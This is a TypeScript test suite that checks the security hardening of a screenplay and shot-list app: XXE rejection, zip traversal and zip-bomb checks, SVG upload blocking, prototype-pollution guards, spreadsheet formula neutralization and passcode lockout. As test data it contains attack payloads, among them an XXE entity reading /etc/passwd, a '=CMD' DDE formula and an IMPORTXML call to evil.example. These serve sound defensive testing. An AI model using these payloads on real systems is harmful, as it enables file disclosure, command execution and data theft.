import { describe, expect, it } from 'vitest';
import { strFromU8, strToU8, unzipSync, zipSync } from 'fflate';
import { createA15DemoDatabase } from '../data/a15BoardSeed';
import { parseFdxScript } from '../lib/scriptParser/fdxParser';
import {
  isUnsafeZipEntryPath,
  validateDocxArchiveSafety,
} from '../lib/scriptParser/docxParser';
import { parseScriptFile } from '../lib/scriptParser';
import { MAX_SCRIPT_FILE_BYTES } from '../lib/scriptParser/types';
import {
  detectImageMimeFromMagicBytes,
  MAX_REF_IMAGE_BYTES,
  validateReferenceImageBytes,
  validateReferenceImageFile,
} from '../lib/image/processReferenceImage';
import {
  assertNoDangerousKeys,
  parseSafeJson,
  validateAndParseSnapshot,
  validateAndParseWorkspaceBackup,
} from '../lib/security/safeJsonImport';
import {
  buildApprovedSnapshotBundle,
  computeContentHash,
  parseImportedSnapshotJson,
} from '../lib/handoff/exportModel';
import {
  escapeCsvCell,
  generateShotListCsv,
  generateWorkbookXlsx,
  neutralizeSpreadsheetFormula,
} from '../lib/handoff/csvXlsxExport';
import { sanitizePdfText } from '../lib/handoff/pdfExport';
import {
  constantTimeEqual,
  evaluateShareLinkAccess,
  GENERIC_SHARE_LINK_ERROR,
  getPasscodeLockoutRemainingMs,
  hashSharePasscode,
  MAX_PASSCODE_ATTEMPTS,
  PASSCODE_LOCKOUT_MS,
  registerFailedPasscodeAttempt,
  verifySharePasscode,
} from '../lib/collaboration/shareLinks';
import { computeBackoffDelayMs, JOB_EXECUTION_TIMEOUT_MS } from '../lib/jobs/jobEngine';

describe('Security Audit Verification Suite', () => {
  describe('Phase 1: Local job engine timeout & bounded backoff', () => {
    it('caps retry backoff delays and exposes a finite execution timeout ceiling', () => {
      expect(JOB_EXECUTION_TIMEOUT_MS).toBeGreaterThan(0);
      expect(JOB_EXECUTION_TIMEOUT_MS).toBeLessThanOrEqual(60_000);
      const d1 = computeBackoffDelayMs(1, 400, 0, () => 0);
      const d2 = computeBackoffDelayMs(2, 400, 0, () => 0);
      const dHigh = computeBackoffDelayMs(20, 400, 0, () => 0);
      expect(d2).toBeGreaterThan(d1);
      expect(dHigh).toBeLessThanOrEqual(12_000);
    });
  });

  describe('Phase 2: Screenplay parser hardening', () => {
    it('rejects FDX files containing DOCTYPE or external ENTITY declarations', () => {
      const xxeDocType = `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><FinalDraft><Content><Paragraph Type="Action"><Text>&xxe;</Text></Paragraph></Content></FinalDraft>`;
      expect(() => parseFdxScript(xxeDocType, 'Test')).toThrow(/DOCTYPE|ENTITY/i);
    });

    it('handles out-of-range numeric XML character references without throwing', () => {
      const fdx = `<FinalDraft><Content><Paragraph Type="Scene Heading"><Text>INT. ROOM - DAY</Text></Paragraph><Paragraph Type="Action"><Text>Safe &#xFFFFFFFF; &#xD800; &#x0007; text.</Text></Paragraph></Content></FinalDraft>`;
      const parsed = parseFdxScript(fdx, 'SafeTest');
      expect(parsed.detectedScenes.length).toBeGreaterThanOrEqual(1);
    });

    it('rejects unsafe zip entry paths (traversal, absolute paths, drive letters, null bytes)', () => {
      expect(isUnsafeZipEntryPath('../evil.xml')).toBe(true);
      expect(isUnsafeZipEntryPath('word/../../etc/passwd')).toBe(true);
      expect(isUnsafeZipEntryPath('/etc/passwd')).toBe(true);
      expect(isUnsafeZipEntryPath('\\windows\\system32\\cmd.exe')).toBe(true);
      expect(isUnsafeZipEntryPath('C:\\evil.xml')).toBe(true);
      expect(isUnsafeZipEntryPath('word/document.xml\0.txt')).toBe(true);
      expect(isUnsafeZipEntryPath('word/document.xml')).toBe(false);
    });

    it('rejects DOCX zip bombs with extreme compression ratios and path traversal entries', () => {
      // Non-ZIP bytes
      expect(() => validateDocxArchiveSafety(strToU8('not a zip file'))).toThrow();

      // Path traversal entry
      const traversalZip = zipSync({
        '../evil.xml': strToU8('<evil/>'),
      });
      expect(() => validateDocxArchiveSafety(traversalZip)).toThrow(/unsafe/i);

      // Highly compressible payload (> 100x compression ratio)
      const bombPayload = new Uint8Array(600_000).fill(0x41);
      const bombZip = zipSync({ 'word/document.xml': bombPayload }, { level: 9 });
      expect(() => validateDocxArchiveSafety(bombZip)).toThrow(/compression ratio/i);

      // Small valid archive passes safety check
      const safeZip = zipSync({
        'word/document.xml': strToU8('<w:document><w:body><w:p>Hello</w:p></w:body></w:document>'),
      });
      expect(() => validateDocxArchiveSafety(safeZip)).not.toThrow();
    });

    it('enforces actual byteLength limit even when file.size lies', async () => {
      const oversized = new Uint8Array(MAX_SCRIPT_FILE_BYTES + 128).fill(0x41);
      await expect(
        parseScriptFile({
          name: 'lying.fountain',
          size: 12,
          arrayBuffer: async () => oversized.buffer,
        })
      ).rejects.toThrow(/exceeds/i);
    });
  });

  describe('Phase 2: Reference image upload validation', () => {
    const pngSig = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const jpegSig = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46]);
    const webpSig = new Uint8Array([
      0x52, 0x49, 0x46, 0x46, 0x24, 0, 0, 0, 0x57, 0x45, 0x42, 0x50,
    ]);

    it('accepts valid PNG, JPEG, and WebP signatures matching MIME type', () => {
      expect(detectImageMimeFromMagicBytes(pngSig)).toBe('image/png');
      expect(detectImageMimeFromMagicBytes(jpegSig)).toBe('image/jpeg');
      expect(detectImageMimeFromMagicBytes(webpSig)).toBe('image/webp');
      expect(validateReferenceImageBytes(pngSig, 'image/png', 'ref.png').valid).toBe(true);
      expect(validateReferenceImageBytes(jpegSig, 'image/jpeg', 'ref.jpg').valid).toBe(true);
      expect(validateReferenceImageBytes(webpSig, 'image/webp', 'ref.webp').valid).toBe(true);
    });

    it('rejects SVG files by extension, MIME, and disguised content', () => {
      expect(
        validateReferenceImageFile({ name: 'x.svg', type: 'image/svg+xml', size: 100 }).valid
      ).toBe(false);
      expect(
        validateReferenceImageFile({ name: 'x.svgz', type: 'image/png', size: 100 }).valid
      ).toBe(false);
      const disguisedSvg = strToU8(
        '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
      );
      const byteCheck = validateReferenceImageBytes(disguisedSvg, 'image/png', 'fake.png');
      expect(byteCheck.valid).toBe(false);
      if (!byteCheck.valid) {
        expect(byteCheck.error).toMatch(/SVG/i);
      }
    });

    it('rejects MIME/signature mismatch and oversized files', () => {
      expect(validateReferenceImageBytes(pngSig, 'image/jpeg', 'mismatch.jpg').valid).toBe(false);
      expect(
        validateReferenceImageFile({
          name: 'huge.png',
          type: 'image/png',
          size: MAX_REF_IMAGE_BYTES + 1,
        }).valid
      ).toBe(false);
    });
  });

  describe('Phase 2: Safe JSON, Zod validation, prototype pollution & snapshot integrity', () => {
    it('blocks prototype pollution keys at top level and nested depth', () => {
      expect(() => parseSafeJson('{"__proto__":{"polluted":true}}')).toThrow(/forbidden key/i);
      expect(() => parseSafeJson('{"nested":{"constructor":{"prototype":{}}}}')).toThrow(
        /forbidden key/i
      );
      expect(() => assertNoDangerousKeys({ ok: { prototype: {} } })).toThrow(/forbidden key/i);
    });

    it('accepts valid approved snapshot bundle and rejects tampered hash or unknown keys', () => {
      const db = createA15DemoDatabase();
      const lh = db.projects[0]!;
      const { jsonText, bundle } = buildApprovedSnapshotBundle(lh, lh.shots);

      const ok = validateAndParseSnapshot(jsonText, computeContentHash);
      expect(ok.contentHash).toBe(bundle.contentHash);

      // Tamper with a field without updating hash
      const tamperedObj = JSON.parse(jsonText) as Record<string, unknown>;
      (tamperedObj.project as Record<string, unknown>).title = 'TAMPERED TITLE';
      expect(() => parseImportedSnapshotJson(JSON.stringify(tamperedObj))).toThrow(
        /integrity check failed/i
      );

      // Inject unknown key rejected by .strict()
      const extraKeyObj = JSON.parse(jsonText) as Record<string, unknown>;
      extraKeyObj.unexpected = 'boom';
      expect(() => parseImportedSnapshotJson(JSON.stringify(extraKeyObj))).toThrow(
        /Snapshot schema validation failed/i
      );
    });

    it('validates workspace backup JSON and rejects backups without an Owner', () => {
      const db = createA15DemoDatabase();
      const valid = validateAndParseWorkspaceBackup(JSON.stringify(db));
      expect(valid.projects.length).toBeGreaterThanOrEqual(1);

      const noOwner = structuredClone(db);
      noOwner.workspace.members = noOwner.workspace.members.map((m) => ({
        ...m,
        role: 'Viewer' as const,
      }));
      expect(() => validateAndParseWorkspaceBackup(JSON.stringify(noOwner))).toThrow(
        /at least one Owner/i
      );
    });
  });

  describe('Phase 3: CSV, XLSX formula neutralization & PDF sanitization', () => {
    it('neutralizes leading formula triggers while leaving numbers and Unicode intact', () => {
      expect(neutralizeSpreadsheetFormula('=CMD|"/C calc"!A0')).toBe("'=CMD|\"/C calc\"!A0");
      expect(neutralizeSpreadsheetFormula('+1+1')).toBe("'+1+1");
      expect(neutralizeSpreadsheetFormula('-2+3')).toBe("'-2+3");
      expect(neutralizeSpreadsheetFormula('@SUM(A1:A2)')).toBe("'@SUM(A1:A2)");
      expect(neutralizeSpreadsheetFormula('\t=1+1')).toBe("'\t=1+1");
      expect(neutralizeSpreadsheetFormula('\r=1+1')).toBe("'\r=1+1");
      expect(neutralizeSpreadsheetFormula('देवनागरी · 日本語 · عربي')).toBe('देवनागरी · 日本語 · عربي');

      expect(escapeCsvCell(42)).toBe('42');
      expect(escapeCsvCell('=1+1')).toBe("'=1+1");
      expect(escapeCsvCell('=HYPERLINK("http://x","y")')).toBe(
        '"\'=HYPERLINK(""http://x"",""y"")"'
      );
    });

    it('neutralizes formula payloads in generated CSV and XLSX sheet XML', async () => {
      const db = createA15DemoDatabase();
      const project = structuredClone(db.projects[0]!);
      const targetShot = project.shots[0]!;
      targetShot.cameraNote = '=SUM(A1:A5)';
      targetShot.dialogue = '@IMPORTXML("https://evil.example","//a")';

      const csv = generateShotListCsv(project, [targetShot]);
      expect(csv.charCodeAt(0)).toBe(0xfeff);
      expect(csv).toContain("'=SUM(A1:A5)");
      expect(csv).toContain("'@IMPORTXML");

      const xlsxBytes = await generateWorkbookXlsx(project, [targetShot]);
      const files = unzipSync(xlsxBytes);
      const sheet1 = strFromU8(files['xl/worksheets/sheet1.xml']!);
      expect(sheet1).toContain('&apos;=SUM(A1:A5)');
      expect(sheet1).toContain('&apos;@IMPORTXML');
    });

    it('strips control characters and truncates overly long PDF text fields', () => {
      const dirty = `Line${String.fromCharCode(0)}One${String.fromCharCode(7)}\n\t${'A'.repeat(600)}`;
      const cleaned = sanitizePdfText(dirty, 100);
      const hasDisallowedControl = [...cleaned].some((ch) => {
        const code = ch.charCodeAt(0);
        return code < 32 && code !== 9 && code !== 10 && code !== 13;
      });
      expect(hasDisallowedControl).toBe(false);
      expect(cleaned.length).toBeLessThanOrEqual(100);
    });
  });

  describe('Phase 4: Constant-time comparison, non-enumerating errors & passcode lockout', () => {
    it('compares tokens in constant time and verifies hashed passcodes', () => {
      expect(constantTimeEqual('abc123', 'abc123')).toBe(true);
      expect(constantTimeEqual('abc123', 'abc124')).toBe(false);
      expect(constantTimeEqual('abc123', 'abc1234')).toBe(false);

      const h = hashSharePasscode('lighthouse24');
      expect(verifySharePasscode('lighthouse24', h)).toBe(true);
      expect(verifySharePasscode('wrong', h)).toBe(false);
    });

    it('returns identical error text for not_found, revoked, and expired links', () => {
      const db = createA15DemoDatabase();
      const base = db.projects[0]!.shareLinks[0]!;

      const rNotFound = evaluateShareLinkAccess(undefined);
      const rRevoked = evaluateShareLinkAccess({ ...base, revoked: true });
      const rExpired = evaluateShareLinkAccess({ ...base, revoked: false, expiresAt: '2020-01-01' });

      expect(rNotFound.status).toBe('not_found');
      expect(rRevoked.status).toBe('revoked');
      expect(rExpired.status).toBe('expired');
      if (
        rNotFound.status !== 'granted' &&
        rRevoked.status !== 'granted' &&
        rExpired.status !== 'granted'
      ) {
        expect(rNotFound.reason).toBe(GENERIC_SHARE_LINK_ERROR);
        expect(rRevoked.reason).toBe(GENERIC_SHARE_LINK_ERROR);
        expect(rExpired.reason).toBe(GENERIC_SHARE_LINK_ERROR);
      }
    });

    it('locks out passcode verification after MAX_PASSCODE_ATTEMPTS failures', () => {
      const now = 1_700_000_000_000;
      let state = { failedAttempts: 0, lockedUntilMs: null as number | null };
      for (let i = 0; i < MAX_PASSCODE_ATTEMPTS - 1; i += 1) {
        state = registerFailedPasscodeAttempt(state, now);
        expect(getPasscodeLockoutRemainingMs(state, now)).toBe(0);
      }
      state = registerFailedPasscodeAttempt(state, now);
      expect(getPasscodeLockoutRemainingMs(state, now)).toBe(PASSCODE_LOCKOUT_MS);
      expect(getPasscodeLockoutRemainingMs(state, now + PASSCODE_LOCKOUT_MS + 1)).toBe(0);
    });
  });
});
